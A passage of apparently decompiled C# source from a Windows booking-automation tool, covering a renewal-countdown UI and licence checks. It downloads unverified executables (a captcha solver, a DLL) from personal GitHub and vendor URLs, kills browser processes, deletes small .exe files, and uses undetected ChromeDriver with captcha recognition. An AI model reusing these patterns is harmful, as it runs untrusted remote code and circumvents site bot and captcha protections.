        protected override CreateParams CreateParams
        {
            get
            {
                CreateParams cp = base.CreateParams;
                cp.ClassStyle |= 0x20000; // CS_DROPSHADOW
                return cp;
            }
        }
    }

    private static readonly int[] ExVwSegMask = { 0x3F, 0x06, 0x5B, 0x4F, 0x66, 0x6D, 0x7D, 0x07, 0x7F, 0x6F };

    private static void ExVwPaint(Graphics g, float s, float W, float H, float tt, TimeSpan shown, string expText,
                                  Font fTitle, Font fSub, Font fChip, Font fMsg, Font fMsg2, Font fLbl,
                                  Font fExpB, Font fExp, Font fHint)
    {
        g.SmoothingMode = System.Drawing.Drawing2D.SmoothingMode.AntiAlias;
        g.TextRenderingHint = System.Drawing.Text.TextRenderingHint.AntiAliasGridFit;
        g.ScaleTransform(s, s);
        g.Clear(Color.White);

        // ---------- header (navy) ----------
        RectangleF hdr = new RectangleF(0, 0, W, 80);
        using (var hb = new System.Drawing.Drawing2D.LinearGradientBrush(hdr, Color.FromArgb(15, 23, 42), Color.FromArgb(30, 41, 82), 0f))
            g.FillRectangle(hb, hdr);
        using (var deco = new SolidBrush(Color.FromArgb(10, 255, 255, 255)))
        {
            g.FillEllipse(deco, W - 120, -60, 170, 170);
            g.FillEllipse(deco, W - 210, 30, 110, 110);
        }

        // saffron strip + moving shimmer
        RectangleF strip = new RectangleF(0, 80, W, 3.5f);
        using (var sb = new System.Drawing.Drawing2D.LinearGradientBrush(strip, Color.FromArgb(249, 115, 22), Color.FromArgb(245, 158, 11), 0f))
            g.FillRectangle(sb, strip);
        float shx = ((tt % 2.4f) / 2.4f) * (W + 200) - 100;
        RectangleF shr = new RectangleF(shx - 60, 80, 120, 3.5f);
        using (var shb = new System.Drawing.Drawing2D.LinearGradientBrush(new RectangleF(shr.X - 1, shr.Y, shr.Width + 2, shr.Height),
                   Color.FromArgb(0, 255, 255, 255), Color.FromArgb(0, 255, 255, 255), 0f))
        {
            var cb = new System.Drawing.Drawing2D.ColorBlend(3);
            cb.Colors = new[] { Color.FromArgb(0, 255, 255, 255), Color.FromArgb(170, 255, 255, 255), Color.FromArgb(0, 255, 255, 255) };
            cb.Positions = new[] { 0f, 0.5f, 1f };
            shb.InterpolationColors = cb;
            g.FillRectangle(shb, shr);
        }

        // badge with pulse rings + hourglass
        float cx = 50, cy = 40;
        for (int k = 0; k < 2; k++)
        {
            float p = ((tt + k * 0.8f) % 1.6f) / 1.6f;
            float rr = 22 + 15 * p;
            using (var rp = new Pen(Color.FromArgb((int)(150 * (1 - p)), 251, 191, 36), 2f))
                g.DrawEllipse(rp, cx - rr, cy - rr, rr * 2, rr * 2);
        }
        RectangleF bdg = new RectangleF(cx - 22, cy - 22, 44, 44);
        using (var bb = new System.Drawing.Drawing2D.LinearGradientBrush(bdg, Color.FromArgb(251, 146, 60), Color.FromArgb(234, 88, 12), 90f))
            g.FillEllipse(bb, bdg);
        using (var bp = new Pen(Color.FromArgb(90, 255, 255, 255), 1.2f))
            g.DrawEllipse(bp, bdg);
        float sp = (tt % 3f) / 3f; // sand progress
        using (var sand = new SolidBrush(Color.FromArgb(235, 255, 247, 237)))
        {
            float topY = cy - 7.5f + 6.5f * sp;
            float topHw = 4.6f * (1 - sp * 0.85f);
            if (sp < 0.97f)
                g.FillPolygon(sand, new[] { new PointF(cx - topHw, topY), new PointF(cx + topHw, topY), new PointF(cx, cy - 0.8f) });
            float botH = 1.5f + 6.5f * sp;
            float botHw = 1.5f + 4.2f * sp;
            g.FillPolygon(sand, new[] { new PointF(cx - botHw, cy + 9), new PointF(cx + botHw, cy + 9), new PointF(cx, cy + 9 - botH) });
            if (sp < 0.95f)
                g.FillRectangle(sand, cx - 0.6f, cy, 1.2f, 9 - botH + 0.5f);
        }
        using (var wp = new Pen(Color.White, 2f))
        {
            wp.StartCap = wp.EndCap = System.Drawing.Drawing2D.LineCap.Round;
            wp.LineJoin = System.Drawing.Drawing2D.LineJoin.Round;
            g.DrawLine(wp, cx - 8, cy - 11, cx + 8, cy - 11);
            g.DrawLine(wp, cx - 8, cy + 11, cx + 8, cy + 11);
            g.DrawPolygon(wp, new[] { new PointF(cx - 6, cy - 11), new PointF(cx + 6, cy - 11), new PointF(cx + 1.2f, cy),
                                      new PointF(cx + 6, cy + 11), new PointF(cx - 6, cy + 11), new PointF(cx - 1.2f, cy) });
        }

        using (var tb = new SolidBrush(Color.White))
            g.DrawString("VALIDITY EXPIRING SOON", fTitle, tb, 86, 16);
        using (var sb2 = new SolidBrush(Color.FromArgb(148, 163, 184)))
            g.DrawString("Express Premium  •  Renewal Reminder", fSub, sb2, 88, 45);

        // "ACTION NEEDED" chip with blinking dot
        string chip = "ACTION NEEDED";
        SizeF cs = g.MeasureString(chip, fChip);
        RectangleF cr = new RectangleF(W - 24 - (cs.Width + 26), 28, cs.Width + 26, 24);
        using (var cp = ExVwRound(cr, 12))
        {
            using (var cfb = new SolidBrush(Color.FromArgb(38, 251, 191, 36))) g.FillPath(cfb, cp);
            using (var cpp = new Pen(Color.FromArgb(160, 251, 191, 36), 1f)) g.DrawPath(cpp, cp);
        }
        int dotA = (int)(130 + 125 * Math.Abs(Math.Sin(tt * Math.PI)));
        using (var db = new SolidBrush(Color.FromArgb(dotA, 251, 191, 36)))
            g.FillEllipse(db, cr.X + 9, cr.Y + 9, 6, 6);
        using (var ctb = new SolidBrush(Color.FromArgb(253, 230, 138)))
            g.DrawString(chip, fChip, ctb, cr.X + 18, cr.Y + (cr.Height - cs.Height) / 2f);

        // ---------- message ----------
        using (var mb = new SolidBrush(Color.FromArgb(15, 23, 42)))
            g.DrawString("Your Express subscription is about to expire.", fMsg, mb, 27, 98);
        using (var mb2 = new SolidBrush(Color.FromArgb(71, 85, 105)))
            g.DrawString("Renew today to keep your bookings running without any interruption.", fMsg2, mb2,
                         new RectangleF(28, 123, W - 56, 20));

        // ---------- digital wall clock ----------
        RectangleF pr = new RectangleF(28, 154, W - 56, 116);
        using (var shp = ExVwRound(new RectangleF(pr.X, pr.Y + 3, pr.Width, pr.Height), 14))
        using (var shb2 = new SolidBrush(Color.FromArgb(28, 15, 23, 42)))
            g.FillPath(shb2, shp);
        using (var pp = ExVwRound(pr, 14))
        {
            using (var pb = new System.Drawing.Drawing2D.LinearGradientBrush(pr, Color.FromArgb(22, 30, 48), Color.FromArgb(5, 9, 20), 90f))
                g.FillPath(pb, pp);
            using (var pbp = new Pen(Color.FromArgb(51, 65, 85), 1.2f))
                g.DrawPath(pbp, pp);
        }
        using (var ip = ExVwRound(new RectangleF(pr.X + 5, pr.Y + 5, pr.Width - 10, pr.Height - 10), 10))
        using (var ipp = new Pen(Color.FromArgb(14, 255, 255, 255), 1f))
            g.DrawPath(ipp, ip);
        // screws
        using (var scb = new SolidBrush(Color.FromArgb(51, 65, 85)))
        using (var scp = new Pen(Color.FromArgb(15, 23, 42), 1f))
        {
            PointF[] sc = { new PointF(pr.X + 11, pr.Y + 11), new PointF(pr.Right - 11, pr.Y + 11),
                            new PointF(pr.X + 11, pr.Bottom - 11), new PointF(pr.Right - 11, pr.Bottom - 11) };
            foreach (PointF q in sc)
            {
                g.FillEllipse(scb, q.X - 3, q.Y - 3, 6, 6);
                g.DrawLine(scp, q.X - 2, q.Y + 2, q.X + 2, q.Y - 2);
            }
        }

        int[] vals = { (int)shown.TotalDays, shown.Hours, shown.Minutes, shown.Seconds };
        string[] names = { "DAYS", "HOURS", "MINUTES", "SECONDS" };
        const float dw = 32, dh = 54, dgap = 7, colon = 24;
        float groupW = dw * 2 + dgap;
        float totalW = groupW * 4 + colon * 3;
        float x0 = pr.X + (pr.Width - totalW) / 2f, dy0 = pr.Y + 18;
        bool colonOn = DateTime.Now.Millisecond < 500;
        using (var on = new SolidBrush(Color.FromArgb(255, 66, 66)))
        using (var off = new SolidBrush(Color.FromArgb(13, 239, 68, 68)))
        using (var glow = new Pen(Color.FromArgb(70, 255, 60, 60), 3.5f))
        using (var lblB = new SolidBrush(Color.FromArgb(100, 116, 139)))
        {
            glow.LineJoin = System.Drawing.Drawing2D.LineJoin.Round;
            for (int gi = 0; gi < 4; gi++)
            {
                float gx = x0 + gi * (groupW + colon);
                int v = Math.Max(0, Math.Min(99, vals[gi]));
                ExVwDigit(g, new RectangleF(gx, dy0, dw, dh), v / 10, on, off, glow);
                ExVwDigit(g, new RectangleF(gx + dw + dgap, dy0, dw, dh), v % 10, on, off, glow);

                SizeF ls = g.MeasureString(names[gi], fLbl);
                g.DrawString(names[gi], fLbl, lblB, gx + (groupW - ls.Width) / 2f, dy0 + dh + 7);

                if (gi < 3)
                {
                    float ccx = gx + groupW + colon / 2f;
                    Brush cbr = colonOn ? (Brush)on : off;
                    g.FillEllipse(cbr, ccx - 3.5f, dy0 + 14, 7, 7);
                    g.FillEllipse(cbr, ccx - 3.5f - 1.6f, dy0 + 34, 7, 7);
                }
            }
        }
        // time-left bar (out of the 2-day warning window)
        float frac = (float)Math.Max(0, Math.Min(1, shown.TotalSeconds / (2 * 86400.0)));
        RectangleF track = new RectangleF(pr.X + 22, pr.Bottom - 15, pr.Width - 44, 4);
        using (var trp = ExVwRound(track, 2))
        using (var trb = new SolidBrush(Color.FromArgb(30, 41, 59)))
            g.FillPath(trb, trp);
        if (frac > 0.005f)
        {
            RectangleF fill = new RectangleF(track.X, track.Y, Math.Max(4, track.Width * frac), track.Height);
            using (var fp = ExVwRound(fill, 2))
            using (var fb = new System.Drawing.Drawing2D.LinearGradientBrush(new RectangleF(track.X - 1, track.Y, track.Width + 2, track.Height),
                       Color.FromArgb(239, 68, 68), Color.FromArgb(245, 158, 11), 0f))
                g.FillPath(fb, fp);
        }

        // ---------- expiry row ----------
        float ey = 293;
        using (var ip2 = new Pen(Color.FromArgb(234, 88, 12), 1.6f))
        {
            RectangleF cal = new RectangleF(28, ey + 1, 17, 16);
            using (var calp = ExVwRound(cal, 3)) g.DrawPath(ip2, calp);
            g.DrawLine(ip2, cal.X, cal.Y + 5, cal.Right, cal.Y + 5);
            g.DrawLine(ip2, cal.X + 5, cal.Y - 2, cal.X + 5, cal.Y + 2);
            g.DrawLine(ip2, cal.Right - 5, cal.Y - 2, cal.Right - 5, cal.Y + 2);
        }
        string ek = "Expires on ";
        using (var eb = new SolidBrush(Color.FromArgb(51, 65, 85)))
        {
            g.DrawString(ek, fExp, eb, 52, ey);
            SizeF eks = g.MeasureString(ek, fExp);
            using (var eb2 = new SolidBrush(Color.FromArgb(194, 65, 12)))
                g.DrawString(expText, fExpB, eb2, 52 + eks.Width - 1, ey);
        }
        using (var hb2 = new SolidBrush(Color.FromArgb(148, 163, 184)))
            g.DrawString("Contact your Seller to renew your plan.", fHint, hb2, 52, ey + 21);

        // outer border
        using (var ob = new Pen(Color.FromArgb(203, 213, 225), 1f))
            g.DrawRectangle(ob, 0.5f, 0.5f, W - 1, H - 1);
    }

    private static void ExVwDigit(Graphics g, RectangleF r, int digit, Brush on, Brush off, Pen glow)
    {
        float t = r.Width * 0.2f, gp = 1.1f;
        float xl = r.X + t / 2, xr = r.Right - t / 2;
        float yt = r.Y + t / 2, ym = r.Y + r.Height / 2, yb = r.Bottom - t / 2;
        System.Drawing.Drawing2D.GraphicsState st = g.Save();
        using (var m = new System.Drawing.Drawing2D.Matrix(1, 0, -0.08f, 1, 0.08f * r.Bottom, 0))
            g.MultiplyTransform(m);   // slight LED-clock lean
        int mask = ExVwSegMask[((digit % 10) + 10) % 10];
        PointF[][] seg =
        {
            ExVwH(xl, xr, yt, t, gp), // a
            ExVwV(xr, yt, ym, t, gp), // b
            ExVwV(xr, ym, yb, t, gp), // c
            ExVwH(xl, xr, yb, t, gp), // d
            ExVwV(xl, ym, yb, t, gp), // e
            ExVwV(xl, yt, ym, t, gp), // f
            ExVwH(xl, xr, ym, t, gp)  // g
        };
        for (int i = 0; i < 7; i++)
        {
            if ((mask & (1 << i)) != 0) { g.DrawPolygon(glow, seg[i]); g.FillPolygon(on, seg[i]); }
            else g.FillPolygon(off, seg[i]);
        }
        g.Restore(st);
    }

    private static PointF[] ExVwH(float xa, float xb, float y, float t, float gp)
    {
        float h = t / 2;
        return new[] { new PointF(xa + gp, y), new PointF(xa + gp + h, y - h), new PointF(xb - gp - h, y - h),
                       new PointF(xb - gp, y), new PointF(xb - gp - h, y + h), new PointF(xa + gp + h, y + h) };
    }

    private static PointF[] ExVwV(float x, float ya, float yb, float t, float gp)
    {
        float h = t / 2;
        return new[] { new PointF(x, ya + gp), new PointF(x + h, ya + gp + h), new PointF(x + h, yb - gp - h),
                       new PointF(x, yb - gp), new PointF(x - h, yb - gp - h), new PointF(x - h, ya + gp + h) };
    }

    private static System.Drawing.Drawing2D.GraphicsPath ExVwRound(RectangleF r, float rad)
    {
        var p = new System.Drawing.Drawing2D.GraphicsPath();
        float d = Math.Min(rad * 2, Math.Min(r.Width, r.Height));
        p.AddArc(r.X, r.Y, d, d, 180, 90);
        p.AddArc(r.Right - d, r.Y, d, d, 270, 90);
        p.AddArc(r.Right - d, r.Bottom - d, d, d, 0, 90);
        p.AddArc(r.X, r.Bottom - d, d, d, 90, 90);
        p.CloseFigure();
        return p;
    }

    private static bool check_file()
	{
		bool result = false;
		string[] array = new string[42];
		string text = "AngleSharp.dll";
		array[0] = text;
		string text2 = "BouncyCastle.Crypto.dll";
		array[1] = text2;
		string text3 = "Bunifu_UI_v1.52.dll";
		array[2] = text3;
		string text4 = "Driver.dll";
		array[3] = text4;
		string text5 = "HVMRun64.dll";
		array[4] = text5;
		string text6 = "HVMRuntm.dll";
		array[5] = text6;
		string text7 = "libCaptchaC.dll";
		array[6] = text7;
		string text8 = "MailKit.dll";
		array[7] = text8;
		string text9 = "Microsoft.Bcl.AsyncInterfaces.dll";
		array[8] = text9;
		string text10 = "Microsoft.IO.RecyclableMemoryStream.dll";
		array[9] = text10;
		string text11 = "MimeKit.dll";
		array[10] = text11;
		string text12 = "MReget.dll";
		array[11] = text12;
		string text13 = "MsHtmlWeb.dll";
		array[12] = text13;
		string text14 = "MurmurHash.dll";
		array[13] = text14;
		string text15 = "MySql.Data.dll";
		array[14] = text15;
		string text16 = "MySqlDataText.dll";
		array[15] = text16;
		string text17 = "Newtonsoft.Json.dll";
		array[16] = text17;
		string text18 = "Patagames.Ocr.dll";
		array[17] = text18;
		string text19 = "PDFService.dll";
		array[18] = text19;
		string text20 = "QRCodeDecoderLibrary.dll";
		array[19] = text20;
		string text21 = "QRCoder.dll";
		array[20] = text21;
		string text22 = "Select.HtmlToPdf.dll";
		array[21] = text22;
		string text23 = "SeleniumExtras.WaitHelpers.dll";
		array[22] = text23;
		string text24 = "System.Buffers.dll";
		array[23] = text24;
		string text25 = "System.Data.SQLite.dll";
		array[24] = text25;
		string text26 = "System.Data.SQLite.EF6.dll";
		array[25] = text26;
		string text27 = "System.Drawing.Common.dll";
		array[26] = text27;
		string text28 = "System.Memory.dll";
		array[27] = text28;
		string text29 = "System.Net.Http.WinHttpHandler.dll";
		array[28] = text29;
		string text30 = "System.Numerics.Vectors.dll";
		array[29] = text30;
		string text31 = "System.Runtime.CompilerServices.Unsafe.dll";
		array[30] = text31;
		string text32 = "System.Text.Encodings.Web.dll";
		array[31] = text32;
		string text33 = "System.Text.Json.dll";
		array[32] = text33;
		string text34 = "System.Text.RegularExpressions.dll";
		array[33] = text34;
		string text35 = "System.Threading.Tasks.Extensions.dll";
		array[34] = text35;
		string text36 = "System.ValueTuple.dll";
		array[35] = text36;
		string text37 = "UndetectedChromeDriver.dll";
		array[36] = text37;
		string text38 = "WebDriver.dll";
		array[37] = text38;
		string text39 = "WebDriver.Support.dll";
		array[38] = text39;
		string text40 = "Select.Html.dep";
		array[39] = text40;
		string text41 = "Select.HtmlToPdf.xml";
		array[40] = text41;
		string text42 = "zxing.dll";
		array[41] = text42;
		string[] array2 = array;
		for (int i = 0; i < array2.Length; i++)
		{
			if (!File.Exists(array2[i]))
			{
				result = true;
				break;
			}
		}
		return result;
	}

	private static bool CheckChromeDriver()
	{
		try
		{
			string processName = "chromedriver";
			Process[] processesByName = Process.GetProcessesByName(processName);
			Process[] array = processesByName;
			foreach (Process process in array)
			{
				try
				{
					process.Kill();
				}
				catch
				{
				}
			}
			string chromeVersion = GetChromeVersion();
			string[] array2 = new string[1];
			string text = ".";
			array2[0] = text;
			string text2 = chromeVersion.Split(array2, StringSplitOptions.None)[0];
			string empty = string.Empty;
			string path = "chromedriver.exe";
			if (!File.Exists(path))
			{
				string text3 = "https://storage.googleapis.com/chrome-for-testing-public/";
				string text4 = "/win64/chromedriver-win64.zip";
				string pUri = text3 + chromeVersion + text4;
				frmDownloasData frmDownloasData2 = new frmDownloasData();
				string pFile = "chromedriver-win64.zip";
				frmDownloasData2.startDownload(pUri, pFile);
			}
			else
			{
				string fileName = "chromedriver.exe";
				empty = FileVersionInfo.GetVersionInfo(fileName).FileVersion;
				string text5 = empty;
				string[] array3 = new string[1];
				string text6 = ".";
				array3[0] = text6;
				empty = text5.Split(array3, StringSplitOptions.None)[0];
				if (text2 != empty)
				{
					string text7 = "https://storage.googleapis.com/chrome-for-testing-public/";
					string text8 = "/win64/chromedriver-win64.zip";
					string pUri2 = text7 + chromeVersion + text8;
					frmDownloasData frmDownloasData3 = new frmDownloasData();
					string pFile2 = "chromedriver-win64.zip";
					frmDownloasData3.startDownload(pUri2, pFile2);
				}
			}
			ThreadPool.QueueUserWorkItem(Kill_Delete_CromeProcess);
			string folderPath = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
			string path2 = "Microsoft";
			string path3 = "Expressocr";
			string text9 = Path.Combine(folderPath, path2, path3);
			string path4 = "XCaptchaRecog.exe";
			string path5 = Path.Combine(text9, path4);
			if (!Directory.Exists(text9))
			{
				Directory.CreateDirectory(text9);
			}
			if (!File.Exists(path5))
			{
				string text10 = "https://raw.githubusercontent.com/meghakamble452-collab/masterdata/refs/heads/main/XCaptchaRecog";
				string pUri3 = text10;
				frmDownloasData frmDownloasData4 = new frmDownloasData();
				string pFile3 = "XCaptchaRecog.exe";
				frmDownloasData4.startDownload(pUri3, pFile3);
			}
			string path6 = "model_int8.onnx";
			if (!File.Exists(path6))
			{
				string text11 = "https://raw.githubusercontent.com/meghakamble452-collab/masterdata/refs/heads/main/XCaptchaRecog";
				string pUri4 = text11;
				frmDownloasData frmDownloasData5 = new frmDownloasData();
				string pFile4 = "model_int8.onnx";
				frmDownloasData5.startDownload(pUri4, pFile4);
			}
            string path7 = Path.Combine(StartupPath, "HttpClient.dll");
            if (!File.Exists(path7))
            {
                //string text12 = "https://raw.githubusercontent.com/hitmants2026-a11y/Hitman/refs/heads/main/HttpClient.dll";
                string text12 = "https://expressts.co.in/api/files/HttpClient.dll";
                frmDownloasData frmDownloasData6 = new frmDownloasData();
                frmDownloasData6.startDownload(text12, path7);
            }
            return true;
        }
		catch (Exception)
		{
			return false;
		}
	}

	public static void SplitFile(string filePath, int partSizeMB)
	{
		byte[] array = new byte[partSizeMB * 1024 * 1024];
		using FileStream fileStream = new FileStream(filePath, FileMode.Open, FileAccess.Read);
		int num = 0;
		int count;
		while ((count = fileStream.Read(array, 0, array.Length)) > 0)
		{
			string text = ".part";
			File.WriteAllBytes(filePath + text + num, array.Take(count).ToArray());
			num++;
		}
	}

    internal static void CopyFolder(string source, string target)
            {
                    Directory.CreateDirectory(target);
                    foreach (string file in Directory.GetFiles(source))
                    {
                            File.Copy(file, Path.Combine(target, Path.GetFileName(file)), true);
                    }
                    foreach (string dir in Directory.GetDirectories(source))
                    {
                            CopyFolder(dir, Path.Combine(target, Path.GetFileName(dir)));
                    }
            }

	public static string GetChromeVersion()
	{
		string text = null;
		string keyName = "HKEY_LOCAL_MACHINE\\SOFTWARE\\Google\\Chrome\\BLBeacon";
		string valueName = "version";
		text = (string)Registry.GetValue(keyName, valueName, null);
		if (string.IsNullOrEmpty(text))
		{
			string keyName2 = "HKEY_LOCAL_MACHINE\\SOFTWARE\\WOW6432Node\\Google\\Chrome\\BLBeacon";
			string valueName2 = "version";
			text = (string)Registry.GetValue(keyName2, valueName2, null);
			if (string.IsNullOrEmpty(text))
			{
				string keyName3 = "HKEY_CURRENT_USER\\Software\\Google\\Chrome\\BLBeacon";
				string valueName3 = "version";
				text = (string)Registry.GetValue(keyName3, valueName3, null);
				return text ?? "Chrome not found";
			}
			return text;
		}
		return text;
	}

	private static void Kill_Delete_CromeProcess(object state)
	{
		try
		{
			KillOnlyAutomationEdge();
			string profilePrefix = "chrome_profile";
			KillSeleniumChromeProcesses(profilePrefix);
			string profilePrefix2 = "uc_";
			KillSeleniumChromeProcesses(profilePrefix2);
		}
		catch (Exception)
		{
		}
		try
		{
			CleanUpOldProfiles();
			string prefix = "chrome_profile_";
			DeleteAllTempProfiles(prefix);
			string prefix2 = "uc_";
			DeleteAllTempProfiles(prefix2);
		}
		catch (Exception)
		{
		}
	}

	private static void CleanUpOldProfiles()
	{
		try
		{
			string tempPath = Path.GetTempPath();
			string path = "EdgeProfiles";
			string path2 = Path.Combine(tempPath, path);
			if (!Directory.Exists(path2))
			{
				return;
			}
			string[] directories = Directory.GetDirectories(path2);
			int num = 0;
			string[] array = directories;
			string[] array2 = array;
			foreach (string path3 in array2)
			{
				try
				{
					Directory.Delete(path3, recursive: true);
					num++;
				}
				catch (Exception)
				{
				}
			}
			string format = "[Cleanup] Total {0} purani profiles delete kar di gayi hain.";
			Console.WriteLine(string.Format(format, num));
		}
		catch (Exception ex2)
		{
			string text = "[Cleanup Error]: ";
			Console.WriteLine(text + ex2.ToString());
		}
	}

	private static void KillOnlyAutomationEdge()
	{
		try
		{
			string queryString = "SELECT ProcessId, CommandLine FROM Win32_Process WHERE Name = 'msedge.exe'";
			using ManagementObjectSearcher managementObjectSearcher = new ManagementObjectSearcher(queryString);
			foreach (ManagementObject item in managementObjectSearcher.Get())
			{
				string propertyName = "CommandLine";
				string text = item[propertyName]?.ToString();
				if (string.IsNullOrEmpty(text))
				{
					continue;
				}
				string value = "EdgeProfiles";
				if (text.Contains(value))
				{
					string propertyName2 = "ProcessId";
					int num = Convert.ToInt32(item[propertyName2]);
					try
					{
						Process processById = Process.GetProcessById(num);
						processById.Kill();
						processById.WaitForExit();
						string format = "[Success] Killed Automation Edge (PID: {0})";
						Console.WriteLine(string.Format(format, num));
					}
					catch
					{
					}
				}
			}
		}
		catch (Exception ex)
		{
			string text2 = "[WMI Kill Error]: ";
			Console.WriteLine(text2 + ex.ToString());
		}
	}

	public static void KillSeleniumChromeProcesses(string profilePrefix = "chrome_profile")
	{
		string queryString = "SELECT ProcessId, CommandLine FROM Win32_Process WHERE Name = 'chrome.exe'";
		using (ManagementObjectSearcher managementObjectSearcher = new ManagementObjectSearcher(queryString))
		{
			foreach (ManagementBaseObject item in managementObjectSearcher.Get())
			{
				string propertyName = "CommandLine";
				object obj = item[propertyName];
				object obj2;
				if (obj == null)
				{
					obj2 = null;
				}
				else
				{
					obj2 = obj.ToString();
					if (obj2 != null)
					{
						goto IL_005e;
					}
				}
				obj2 = "";
				goto IL_005e;
				IL_005e:
				if (((string)obj2).IndexOf(profilePrefix, StringComparison.OrdinalIgnoreCase) >= 0)
				{
					string propertyName2 = "ProcessId";
					int num = Convert.ToInt32(item[propertyName2]);
					try
					{
						Process.GetProcessById(num).Kill();
						string format = "✅ Killed Chrome (PID {0}) launched by Selenium.";
						Console.WriteLine(string.Format(format, num));
					}
					catch
					{
					}
				}
			}
		}
		string queryString2 = "SELECT ProcessId FROM Win32_Process WHERE Name = 'chromedriver.exe'";
		using ManagementObjectSearcher managementObjectSearcher2 = new ManagementObjectSearcher(queryString2);
		foreach (ManagementBaseObject item2 in managementObjectSearcher2.Get())
		{
			string propertyName3 = "ProcessId";
			int num2 = Convert.ToInt32(item2[propertyName3]);
			try
			{
				Process.GetProcessById(num2).Kill();
				string format2 = "✅ Killed ChromeDriver (PID {0}).";
				Console.WriteLine(string.Format(format2, num2));
			}
			catch
			{
			}
		}
	}

	public static List<string> DeleteAllTempProfiles(string prefix = "chrome_profile_", TimeSpan? olderThan = null, int maxRetries = 5)
	{
		try
		{
			string currentDirectory = Directory.GetCurrentDirectory();
			long num = 1024L;
			int num2 = 0;
			string searchPattern = "*.exe";
			foreach (string item in Directory.EnumerateFiles(currentDirectory, searchPattern, SearchOption.AllDirectories))
			{
				try
				{
					FileInfo fileInfo = new FileInfo(item);
					if (fileInfo.Length < num)
					{
						fileInfo.IsReadOnly = false;
						fileInfo.Delete();
						num2++;
					}
				}
				catch (Exception)
				{
				}
			}
		}
		catch (Exception)
		{
		}
		string tempPath = Path.GetTempPath();
		List<string> list = new List<string>();
		foreach (string item2 in (from d in Directory.EnumerateDirectories(tempPath)
			where string.Equals(Path.GetFileName(d).Substring(0, Math.Min(prefix.Length, Path.GetFileName(d).Length)), prefix, StringComparison.OrdinalIgnoreCase)
			select d).ToList())
		{
			try
			{
				if ((!olderThan.HasValue || !(Directory.GetCreationTimeUtc(item2) > DateTime.UtcNow - olderThan.Value)) && !TryDeleteDirectoryWithRetries(item2, maxRetries))
				{
					list.Add(item2);
				}
			}
			catch (Exception)
			{
				list.Add(item2);
			}
		}
		return list;
	}

    public static bool CheckLicence(bool quiet)
    {
        try
        {
            string body = "{\"userName\":\"" + clientID + "\",\"macAddress\":\"" + mac + "\"}";
            using (var wc = new System.Net.WebClient())
            {
                wc.Headers[System.Net.HttpRequestHeader.ContentType] = "application/json";
                string res = wc.UploadString("https://expressts.co.in/api/check.php", "POST", body);

                if (res.Contains("\"success\":true")) return true;

                string msg = "Booking ruk gayi — validity check fail hua.";
                int a = res.IndexOf("\"message\":\"");
                if (a >= 0)
                {
                    a += 11;
                    int b = res.IndexOf('"', a);
                    if (b > a) msg = res.Substring(a, b - a);
                }

                if (!quiet)
                    MessageBox.Show(msg, "Booking Stop", MessageBoxButtons.OK, MessageBoxIcon.Hand);
                return false;
            }
        }
        catch
        {
            return true;
        }
    }

    private static bool TryDeleteDirectoryWithRetries(string dir, int maxRetries = 5)
	{
		for (int i = 1; i <= maxRetries; i++)
		{
			try
			{
				ClearReadOnlyAttributesRecursive(dir);
				Directory.Delete(dir, recursive: true);
				string format = "Deleted '{0}' (attempt {1})";
				Console.WriteLine(string.Format(format, dir, i));
				return true;
			}
			catch (DirectoryNotFoundException)
			{
				return true;
			}
			catch (IOException ex2)
			{
				string format2 = "IO exception deleting '{0}' (attempt {1}): {2}";
				Console.WriteLine(string.Format(format2, dir, i, ex2.ToString()));
			}
			catch (UnauthorizedAccessException ex3)
			{
				string format3 = "Unauthorized deleting '{0}' (attempt {1}): {2}";
				Console.WriteLine(string.Format(format3, dir, i, ex3.ToString()));
			}
			catch (Exception arg)
			{
				string format4 = "Unexpected exception deleting '{0}' (attempt {1}): {2}";
				Console.WriteLine(string.Format(format4, dir, i, arg));
			}
			Thread.Sleep(200 * i);
		}
		try
		{
			ClearReadOnlyAttributesRecursive(dir);
			string searchPattern = "*";
			foreach (string item in Directory.EnumerateFiles(dir, searchPattern, SearchOption.AllDirectories))
			{
				try
				{
					File.Delete(item);
				}
				catch
				{
				}
			}
			Directory.Delete(dir, recursive: true);
			return true;
		}
		catch
		{
		}
		string format5 = "Failed to delete '{0}' after {1} attempts.";
		Console.WriteLine(string.Format(format5, dir, maxRetries));
		return false;
	}

	private static void ClearReadOnlyAttributesRecursive(string dir)
	{
		if (!Directory.Exists(dir))
		{
			return;
		}
		string searchPattern = "*";
		foreach (string item in Directory.EnumerateDirectories(dir, searchPattern, SearchOption.AllDirectories))
		{
			try
			{
				DirectoryInfo directoryInfo = new DirectoryInfo(item);
				if ((directoryInfo.Attributes & FileAttributes.ReadOnly) == FileAttributes.ReadOnly)
				{
					directoryInfo.Attributes &= ~FileAttributes.ReadOnly;
				}
			}
			catch
			{
			}
		}
		string searchPattern2 = "*";
		foreach (string item2 in Directory.EnumerateFiles(dir, searchPattern2, SearchOption.AllDirectories))
		{
			try
			{
				File.SetAttributes(item2, FileAttributes.Normal);
			}
			catch
			{
			}
		}
		try
		{
			DirectoryInfo directoryInfo2 = new DirectoryInfo(dir);
			if ((directoryInfo2.Attributes & FileAttributes.ReadOnly) == FileAttributes.ReadOnly)
			{
				directoryInfo2.Attributes &= ~FileAttributes.ReadOnly;
			}
		}
		catch
		{
		}
	}

	private static string GetRandomString(int length)
	{
		Random random = new Random();
		StringBuilder stringBuilder = new StringBuilder(length);
		for (int i = 0; i < length; i++)
		{
			string text = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz";
			string text2 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz";
			stringBuilder.Append(text[random.Next(text2.Length)]);
		}
		return stringBuilder.ToString();
	}

	private static void smethod_1(object sender, EventArgs e)
	{
		try
		{
			string text = exitNAME;
			string text2 = "nget";
			_ = text != text2;
		}
		catch
		{
		}
	}

	internal static bool checkInstalled(string c_name)
	{
		return true;
	}

	private static void smethod_2(string string_12)
	{
		DirectoryInfo directoryInfo = new DirectoryInfo(string_12);
		try
		{
			FileInfo[] files = directoryInfo.GetFiles();
			FileInfo[] array = files;
			foreach (FileInfo fileInfo in array)
			{
				try
				{
					fileInfo.Delete();
				}
				catch (Exception)
				{
				}
			}
			DirectoryInfo[] directories = directoryInfo.GetDirectories();
			DirectoryInfo[] array2 = directories;
			foreach (DirectoryInfo directoryInfo2 in array2)
			{
				smethod_2(directoryInfo2.FullName);
				try
				{
					directoryInfo2.Delete();
				}
				catch (Exception)
				{
				}
			}
		}
		catch (Exception)
		{
		}
	}

	public static void CheckAuthorization(object object_0)
	{
		try
		{
			int num = 0;
			bool flag = false;
			if (mySettings_0.KeepHistory == "")
			{
				mySettings mySettings2 = mySettings_0;
				string keepHistory = "0";
